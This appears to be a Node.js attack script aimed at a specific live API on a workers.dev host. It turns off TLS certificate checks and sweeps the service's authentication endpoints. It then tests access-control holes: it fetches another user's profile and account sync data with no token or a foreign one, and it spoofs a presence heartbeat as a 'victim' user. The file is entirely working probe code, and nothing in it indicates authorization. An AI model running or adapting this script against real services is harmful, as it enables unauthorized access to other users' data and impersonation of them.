const https = require("https");

const HOST = "kernl-api.00msingh0911.workers.dev";
const IPS = ["188.114.97.0", "188.114.96.0"];
const AT = process.env.KERNL_TOKEN || "";
let rr = 0;

function req(path, method = "GET", body = null, headers = {}) {
  return new Promise((res) => {
    const h = { Host: HOST, "Content-Type": "application/json", ...headers };
    if (body) h["Content-Length"] = Buffer.byteLength(body);
    const r = https.request({ host: IPS[rr++ % 2], servername: HOST, port: 443, path: encodeURI(path), method, rejectUnauthorized: false, headers: h },
      (resp) => {
        let d = "";
        resp.on("data", c => d += c);
        resp.on("end", () => res({ path, method, s: resp.statusCode, t: d.slice(0, 260) }));
      });
    r.on("error", e => res({ path, method, s: 0, e: e.code }));
    r.setTimeout(15000, () => r.destroy());
    if (body) r.write(body);
    r.end();
  });
}

(async () => {
  const auth = AT ? { authorization: "Bearer " + AT } : {};
  const out = {};

  for (const p of ["/v1/auth/register", "/v1/auth/login", "/v1/auth/logout", "/v1/auth/refresh",
    "/v1/auth/forgot", "/v1/auth/reset", "/v1/auth/verify", "/v1/auth/discord", "/v1/auth/oauth"]) {
    out["GET " + p] = await req(p, "GET");
    out["POST " + p] = await req(p, "POST", "{}");
  }

  out["me"] = await req("/v1/me", "GET", null, auth);
  out["users search"] = await req("/v1/users/search?q=a", "GET", null, auth);

  const uid = process.env.KERNL_UID || "";
  if (uid) {
    out["user by id"] = await req("/v1/users/" + uid, "GET", null, auth);
    out["acct sync unauth"] = await req("/v1/sync?group=acct:" + uid);
    out["acct sync foreign"] = await req("/v1/sync?group=acct:" + uid, "GET", null, auth);
  }

  out["presence spoof"] = await req("/v1/presence/heartbeat", "POST",
    JSON.stringify({ platform: "android", userId: "usr_other", username: "victim" }), auth);

  console.log(JSON.stringify(out, null, 1));
})();
